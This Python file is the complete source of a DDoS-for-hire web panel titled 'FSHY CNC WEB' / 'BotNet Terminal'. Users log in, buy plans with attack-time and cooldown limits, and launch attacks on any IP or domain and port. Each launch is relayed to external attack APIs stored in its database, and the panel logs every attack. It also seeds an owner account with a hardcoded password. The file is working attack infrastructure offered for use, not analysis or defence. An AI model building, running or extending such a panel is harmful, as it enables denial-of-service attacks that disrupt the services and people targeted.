import http.server, socketserver, datetime, os, sqlite3, hashlib, urllib.parse, time, urllib.request, json, random, re

PORT = 5445
DB_FILE = ".infra_master.db"
SESSIONS = {} 

def init_db():
    with sqlite3.connect(DB_FILE) as conn:
        conn.execute('CREATE TABLE IF NOT EXISTS users (user TEXT PRIMARY KEY, pass TEXT, rank TEXT, expiry INTEGER, cooldown_end INTEGER DEFAULT 0, plan_id INTEGER DEFAULT 0, status TEXT DEFAULT "VERIFIED")')
        conn.execute('CREATE TABLE IF NOT EXISTS plans (id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT, time_limit INTEGER, cooldown INTEGER, price TEXT, concurrents INTEGER DEFAULT 1)')
        conn.execute('CREATE TABLE IF NOT EXISTS methods (name TEXT PRIMARY KEY)')
        conn.execute('CREATE TABLE IF NOT EXISTS apis (id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT, url TEXT)')
        conn.execute('CREATE TABLE IF NOT EXISTS ongoing (id INTEGER PRIMARY KEY AUTOINCREMENT, target TEXT, port TEXT, end_time INTEGER, user TEXT, method TEXT, timestamp INTEGER)')
        conn.execute('CREATE TABLE IF NOT EXISTS blacklist (target TEXT PRIMARY KEY)')
        conn.execute('CREATE TABLE IF NOT EXISTS logs (id INTEGER PRIMARY KEY AUTOINCREMENT, user TEXT, type TEXT, data TEXT, timestamp INTEGER)')
        
        try: 
            conn.execute('ALTER TABLE ongoing ADD COLUMN timestamp INTEGER DEFAULT 0')
        except: 
            pass

        h = hashlib.sha256("fshy1337".encode()).hexdigest()
        conn.execute('INSERT OR IGNORE INTO users VALUES ("admin", ?, "OWNER", 4070908800, 0, 0, "VERIFIED")', (h,))
        
        conn.commit()

class ThreadedHTTPServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True

class MasterHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, format, *args): return

    def get_auth(self):
        cookies = dict(urllib.parse.parse_qsl(self.headers.get('Cookie', '').replace('; ', '&')))
        u = SESSIONS.get(cookies.get('auth_token'))
        if not u: return None
        with sqlite3.connect(DB_FILE) as c: 
            return c.execute("""SELECT users.user, users.rank, users.expiry, users.cooldown_end, 
                               plans.time_limit, plans.cooldown, plans.name, users.plan_id, plans.concurrents, users.status 
                               FROM users LEFT JOIN plans ON users.plan_id = plans.id 
                               WHERE users.user=?""", (u,)).fetchone()

    def get_style(self):
        return """<style>
            :root {
                --bg: #0f172a;
                --sidebar: #1e293b;
                --panel: #1e293b;
                --accent: #38bdf8;
                --accent-hover: #0ea5e9;
                --border: #334155;
                --text-main: #f8fafc;
                --text-dim: #94a3b8;
                --danger: #ef4444;
            }
            body {
                background: var(--bg);
                color: var(--text-main);
                font-family: 'Segoe UI', Roboto, Helvetica, Arial, sans-serif;
                margin: 0;
                display: flex;
                flex-direction: column;
                height: 100vh;
                -webkit-font-smoothing: antialiased;
            }
            .top-bar {
                height: 56px;
                background: #0f172a;
                border-bottom: 1px solid var(--border);
                display: flex;
                align-items: center;
                padding: 0 24px;
                justify-content: space-between;
                font-size: 13px;
                font-weight: 600;
                letter-spacing: 0.5px;
            }
            .container { display: flex; flex: 1; overflow: hidden; }
            .sidebar {
                width: 240px;
                background: var(--sidebar);
                padding: 24px;
                border-right: 1px solid var(--border);
                display: flex;
                flex-direction: column;
                gap: 8px;
            }
            .sidebar h3 { font-size: 14px; color: var(--text-dim); margin-bottom: 15px; letter-spacing: 1px; }
            .sidebar a {
                color: var(--text-main);
                text-decoration: none;
                padding: 10px 12px;
                border-radius: 6px;
                font-size: 13px;
                transition: background 0.2s;
            }
            .sidebar a:hover { background: rgba(255,255,255,0.05); }
            .main { flex: 1; padding: 40px; overflow-y: auto; background: #0f172a; }
            .box {
                border: 1px solid var(--border);
                padding: 24px;
                background: var(--panel);
                border-radius: 12px;
                margin-bottom: 24px;
                box-shadow: 0 4px 6px -1px rgba(0, 0, 0, 0.1);
            }
            input, select {
                display: block;
                width: 100%;
                margin: 12px 0;
                padding: 12px;
                background: #0f172a;
                border: 1px solid var(--border);
                border-radius: 8px;
                color: var(--text-main);
                box-sizing: border-box;
            }
            button {
                display: block;
                width: 100%;
                padding: 12px;
                background: var(--accent);
                color: #fff;
                border: none;
                border-radius: 8px;
                font-weight: 700;
                cursor: pointer;
                transition: transform 0.1s, background 0.2s;
            }
            button:hover { background: var(--accent-hover); }
            button:active { transform: scale(0.98); }
            .btn-attack { background: var(--danger); }
            .btn-attack:hover { background: #dc2626; }
            table { width: 100%; border-collapse: collapse; margin-top: 20px; }
            th { text-align: left; font-size: 12px; color: var(--text-dim); padding: 12px; border-bottom: 2px solid var(--border); }
            td { padding: 12px; border-bottom: 1px solid var(--border); font-size: 14px; }
            .countdown { color: var(--accent); font-weight: bold; font-family: monospace; }
            .badge {
                padding: 4px 8px;
                background: rgba(56, 189, 248, 0.1);
                color: var(--accent);
                font-size: 11px;
                border-radius: 4px;
                border: 1px solid rgba(56, 189, 248, 0.2);
            }
        </style>
        <script>
            setInterval(function(){ 
                let timers = document.getElementsByClassName("countdown");
                for(let t of timers) {
                    let val = parseInt(t.innerText);
                    if(val > 0) t.innerText = val - 1;
                    else location.reload();
                }
            }, 1000);
        </script>"""

    def base_render(self, title, content):
        auth = self.get_auth()
        if not auth: return self.render_login()
        with sqlite3.connect(DB_FILE) as c:
            atks = c.execute("SELECT COUNT(*) FROM ongoing WHERE end_time > ?", (int(time.time()),)).fetchone()
        top = f"<div class='top-bar'><span>GLOBAL ONGOING ATTACKS: {atks[0]}</span><span>{auth[0]} | {auth[6] or 'FREE'} | {auth[8] or 1} CONS</span></div>"
        nav = f"<div class='sidebar'><h3 style='color:var(--accent); text-shadow: 0 0 10px rgba(0,255,65,0.2);'>FSHY CNC WEB</h3><a href='/'>DASHBOARD</a><a href='/attack'>ATTACK</a><a href='/myplan'>MY PLAN</a><a href='/purchase'>PURCHASE</a>"
        if auth[1] == "OWNER": 
            nav += "<a href='/admin' style='color:orange'>ADMIN</a>"
            nav += "<a href='/logs' style='color:cyan'>LOGS</a>"
        nav += "<a href='/logout' style='color:red;margin-top:auto;'>EXIT</a></div>"
        self.send_response(200); self.send_header("Content-type", "text/html"); self.end_headers()
        self.wfile.write(f"<html><head>{self.get_style()}</head><body>{top}<div class='container'>{nav}<div class='main'><h2>{title}</h2>{content}</div></div></body></html>".encode())

    def render_login(self, error=False):
        self.send_response(200); self.send_header("Content-type", "text/html"); self.end_headers()
        err = "<p style='color:red'>Invalid Credentials</p>" if error else ""
        self.wfile.write(f"<html><head>{self.get_style()}</head><body style='display:flex;align-items:center;justify-content:center;'><div class='box' style='width:300px;'><h3>LOGIN</h3>{err}<form action='/login' method='POST'><input name='u' placeholder='User' required><input name='p' type='password' placeholder='Pass' required><button type='submit'>ENTER</button></form></div></body></html>".encode())

    def do_GET(self):
        auth = self.get_auth()
        if not auth: return self.render_login()
        now = int(time.time())

        if self.path == "/": 
            with sqlite3.connect(DB_FILE) as c:
                last = c.execute("SELECT target, port, method, timestamp FROM ongoing WHERE user=? ORDER BY id DESC LIMIT 5", (auth[0],)).fetchall()
            history = "<table><tr><th>Target</th><th>Port</th><th>Method</th><th>Date</th></tr>"
            for l in last: history += f"<tr><td>{l[0]}</td><td>{l[1]}</td><td>{l[2]}</td><td>{datetime.datetime.fromtimestamp(l[3]).strftime('%Y-%m-%d %H:%M') if l[3] else 'N/A'}</td></tr>"
            history += "</table>"
            self.base_render("DASHBOARD", f"<div class='box'>Welcome, {auth[0]}<br>Rank: {auth[1]}</div><div class='box'><h3>LAST ATTACKED</h3>{history}</div>")
        
        elif self.path == "/attack":
            rem_cd = max(0, auth[3] - now)
            with sqlite3.connect(DB_FILE) as c: 
                m_list = c.execute("SELECT name FROM methods").fetchall()
                ongoing = c.execute("SELECT target, port, end_time, method FROM ongoing WHERE user=? AND end_time > ?", (auth[0], now)).fetchall()
            m_opts = "".join([f"<option>{m[0]}</option>" for m in m_list])
            content = f"<div class='box'><h3>1 Con Optimized For 15 - 20Gb Free Network</h3>"
            if rem_cd > 0 and auth[1] != "OWNER":
                content += f"<p style='color:red;'>COOLDOWN: <span class='countdown'>{rem_cd}</span>s</p>"
            else:
                content += f"<form action='/launch' method='POST'><input name='t' placeholder='IP or Domain' required><input name='p' placeholder='Port' required><input name='d' placeholder='Duration' required><select name='m'>{m_opts}</select><button type='submit' class='btn-attack'>LAUNCH</button></form>"
            content += "</div><div class='box'><h3>ONGOING</h3><table>"
            for atk in ongoing: content += f"<tr><td>{atk[0]}</td><td>{atk[1]}</td><td><span class='countdown'>{atk[2]-now}</span>s</td><td>{atk[3]}</td></tr>"
            content += "</table></div>"; self.base_render("BotNet Terminal", content)

        elif self.path == "/myplan":
            content = f"<div class='box'><h3>PLAN: {auth[6] or 'FREE'}</h3>Time: {auth[4] or 30}s<br>CD: {auth[5] or 120}s<br>Cons: {auth[8] or 1}</div>"
            self.base_render("MY PLAN", content)

        elif self.path == "/purchase":
            with sqlite3.connect(DB_FILE) as c: plans = c.execute("SELECT name, time_limit, price, concurrents, cooldown FROM plans").fetchall()
            content = "<div style='display:grid;grid-template-columns:repeat(auto-fit, minmax(250px, 1fr));gap:15px;'>"
            for p in plans: content += f"<div class='box'><h3 style='color:var(--neon)'>{p[0]}</h3>Price: {p[2]}<br>Time: {p[1]}s<br>Conc: {p[3]}<br>CD: {p[4]}s</div>"
            content += "</div>"; self.base_render("PRICES", content)

        elif self.path == "/logs" and auth[1] == "OWNER":
            with sqlite3.connect(DB_FILE) as c:
                sys_logs = c.execute("SELECT user, type, data, timestamp FROM logs ORDER BY id DESC LIMIT 50").fetchall()
            log_table = "<table><tr><th>User</th><th>Type</th><th>Details</th><th>Time</th></tr>"
            for sl in sys_logs: log_table += f"<tr><td>{sl[0]}</td><td>{sl[1]}</td><td>{sl[2]}</td><td>{datetime.datetime.fromtimestamp(sl[3]).strftime('%H:%M:%S') if sl[3] else 'N/A'}</td></tr>"
            log_table += "</table>"
            self.base_render("SYSTEM LOGS", f"<div class='box'>{log_table}</div>")

        elif self.path == "/admin" and auth[1] == "OWNER":
            with sqlite3.connect(DB_FILE) as c:
                u_list = c.execute("SELECT user, rank, plan_id FROM users").fetchall()
                p_list = c.execute("SELECT id, name, time_limit, cooldown, concurrents, price FROM plans").fetchall()
                a_list = c.execute("SELECT id, name, url FROM apis").fetchall()
                m_list = c.execute("SELECT name FROM methods").fetchall()
                bl = c.execute("SELECT target FROM blacklist").fetchall()
            content = f"<div class='box'><h3>PLAN EDITOR</h3><form action='/admin_edit_plan' method='POST'><input name='id' placeholder='ID (Empty = New)'><input name='n' placeholder='Name'><input name='t' placeholder='Time'><input name='c' placeholder='CD'><input name='con' placeholder='Conc'><input name='pr' placeholder='Price'><button type='submit'>SAVE PLAN</button></form><table>"
            for p in p_list: content += f"<tr><td>ID:{p[0]}</td><td>{p[1]}</td><td><a href='/admin_del_plan?id={p[0]}' style='color:red'>DEL</a></td></tr>"
            content += "</table></div><div class='box'><h3>BLACKLIST</h3>"
            for b in bl: content += f"<span class='badge'>{b[0]} <a href='/admin_del_bl?t={b[0]}' style='color:red'>[X]</a></span>"
            content += "<form action='/admin_add_bl' method='POST'><input name='t' placeholder='Target IP'><button type='submit'>BLOCK</button></form></div>"
            content += "<div class='box'><h3>METHODS</h3>"
            for m in m_list: content += f"<span class='badge'>{m[0]} <a href='/admin_del_method?n={m[0]}' style='color:red'>[X]</a></span>"
            content += "<form action='/admin_add_method' method='POST'><input name='n' placeholder='Method Name'><button type='submit'>ADD METHOD</button></form></div>"
            content += "<div class='box'><h3>USERS</h3><form action='/admin_edit_user' method='POST'><input name='u' placeholder='User'><input name='p' placeholder='New Pass'><select name='r'><option>USER</option><option>OWNER</option></select><input name='pid' placeholder='Plan ID'><button type='submit'>SAVE USER</button></form><table>"
            for u in u_list: content += f"<tr><td>{u[0]}</td><td>{u[1]}</td><td>PID:{u[2]}</td><td><a href='/admin_del_user?u={u[0]}' style='color:red'>DEL</a></td></tr>"
            content += "</table></div><div class='box'><h3>APIs</h3><form action='/admin_add_api' method='POST'><input name='n' placeholder='Name'><input name='u' placeholder='URL'><button type='submit'>ADD API</button></form><table>"
            for a in a_list: content += f"<tr><td>{a[1]}</td><td><a href='/admin_del_api?id={a[0]}' style='color:red'>DEL</a></td></tr>"
            content += "</table></div>"; self.base_render("ADMIN PANEL", content)

        elif self.path == "/logout":
            self.send_response(302); self.send_header("Set-Cookie", "auth_token=; Path=/; Expires=Thu, 01 Jan 1970 00:00:00 GMT"); self.send_header("Location", "/"); self.end_headers()
        
        elif self.path.startswith("/admin_del_") and auth[1] == "OWNER":
            params = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
            with sqlite3.connect(DB_FILE) as c:
                if "_user" in self.path: c.execute("DELETE FROM users WHERE user=?", (params.get('u', [''])[0],))
                elif "_api" in self.path: c.execute("DELETE FROM apis WHERE id=?", (params.get('id', [''])[0],))
                elif "_plan" in self.path: c.execute("DELETE FROM plans WHERE id=?", (params.get('id', [''])[0],))
                elif "_bl" in self.path: c.execute("DELETE FROM blacklist WHERE target=?", (params.get('t', [''])[0],))
                elif "_method" in self.path: c.execute("DELETE FROM methods WHERE name=?", (params.get('n', [''])[0],))
                c.commit(); self.send_response(302); self.send_header("Location", "/admin"); self.end_headers()

    def do_POST(self):
        length = int(self.headers.get('content-length', 0))
        qs = urllib.parse.parse_qs(self.rfile.read(length).decode())
        def gv(k): return qs.get(k, [''])[0].strip()
        now = int(time.time())

        if self.path == "/login":
            u, p = gv('u'), gv('p')
            ph = hashlib.sha256(p.encode()).hexdigest()
            with sqlite3.connect(DB_FILE) as c:
                if c.execute("SELECT user FROM users WHERE user=? AND pass=?", (u, ph)).fetchone():
                    t = os.urandom(16).hex(); SESSIONS[t] = u
                    c.execute("INSERT INTO logs (user, type, data, timestamp) VALUES (?,?,?,?)", (u, "LOGIN", "Successful Login", now))
                    c.commit()
                    self.send_response(302); self.send_header("Set-Cookie", f"auth_token={t}; Path=/; HttpOnly"); self.send_header("Location", "/"); self.end_headers(); return
                c.execute("INSERT INTO logs (user, type, data, timestamp) VALUES (?,?,?,?)", (u or "Unknown", "FAILED LOGIN", "Invalid Password", now))
                c.commit()
            self.render_login(error=True); return

        auth = self.get_auth()
        if not auth: return
        with sqlite3.connect(DB_FILE) as c:
            if self.path == "/launch":
                limit, cd_val, conc = (int(auth[4] or 30), int(auth[5] or 300), int(auth[8] or 1)) if auth[7] != 0 else (30, 300, 1)
                target, port, duration, method = gv('t'), gv('p'), gv('d'), gv('m')
                
                is_ip = re.match(r"^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$", target)
                is_web = re.match(r"^[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$", target)
                if not (is_ip or is_web): return self.base_render("ERROR", "Invalid Format")
                if c.execute("SELECT target FROM blacklist WHERE target=?", (target,)).fetchone(): return self.base_render("ERROR", "Blacklisted")
                if now < auth[3] and auth[1] != "OWNER": return self.base_render("ERROR", "Cooldown Active")
                active = c.execute("SELECT COUNT(*) FROM ongoing WHERE user=? AND end_time > ?", (auth[0], now)).fetchone()
                if active[0] >= conc and auth[1] != "OWNER": return self.base_render("ERROR", "Concurrents Full")
                if int(duration) > limit and auth[1] != "OWNER": return self.base_render("ERROR", "Time Exceeded")
                
                api_list = c.execute("SELECT url FROM apis").fetchall()
                if not api_list: return self.base_render("ERROR", "No APIs")
                call = random.choice(api_list)[0].replace("[T]", target).replace("[P]", port).replace("[D]", duration).replace("[M]", method)
                try:
                    urllib.request.urlopen(call, timeout=10)
                    c.execute("UPDATE users SET cooldown_end=? WHERE user=?", (now + cd_val, auth[0]))
                    c.execute("INSERT INTO ongoing (target, port, end_time, user, method, timestamp) VALUES (?,?,?,?,?,?)", (target, port, now + int(duration), auth[0], method, now))
                    c.execute("INSERT INTO logs (user, type, data, timestamp) VALUES (?,?,?,?)", (auth[0], "ATTACK", f"{method} on {target}:{port}", now))
                    c.commit(); self.send_response(302); self.send_header("Location", "/attack"); self.end_headers()
                except: return self.base_render("ERROR", "API Failure")

            elif auth[1] == "OWNER":
                if self.path == "/admin_edit_plan":
                    p_id = gv('id')
                    if p_id: c.execute("UPDATE plans SET name=?, time_limit=?, cooldown=?, concurrents=?, price=? WHERE id=?", (gv('n'), gv('t'), gv('c'), gv('con'), gv('pr'), p_id))
                    else: c.execute("INSERT INTO plans (name, time_limit, cooldown, concurrents, price) VALUES (?,?,?,?,?)", (gv('n'), gv('t'), gv('c'), gv('con'), gv('pr')))
                elif self.path == "/admin_edit_user":
                    exists = c.execute("SELECT user FROM users WHERE user=?", (gv('u'),)).fetchone()
                    if exists:
                        if gv('p'): c.execute("UPDATE users SET pass=?, rank=?, plan_id=? WHERE user=?", (hashlib.sha256(gv('p').encode()).hexdigest(), gv('r'), gv('pid') or 0, gv('u')))
                        else: c.execute("UPDATE users SET rank=?, plan_id=? WHERE user=?", (gv('r'), gv('pid') or 0, gv('u')))
                    else: c.execute("INSERT INTO users VALUES (?, ?, ?, 4070908800, 0, ?, 'VERIFIED')", (gv('u'), hashlib.sha256(gv('p').encode()).hexdigest(), gv('r'), gv('pid') or 0))
                elif self.path == "/admin_add_api": c.execute("INSERT INTO apis (name, url) VALUES (?,?)", (gv('n'), gv('u')))
                elif self.path == "/admin_add_method": c.execute("INSERT OR IGNORE INTO methods VALUES (?)", (gv('n'),))
                elif self.path == "/admin_add_bl": c.execute("INSERT OR IGNORE INTO blacklist VALUES (?)", (gv('t'),))
                c.commit(); self.send_response(302); self.send_header("Location", "/admin"); self.end_headers()

if __name__ == "__main__":
    init_db()
    server = ThreadedHTTPServer(("", PORT), MasterHandler)
    print(f"Panel Online: {PORT}")
    server.serve_forever()
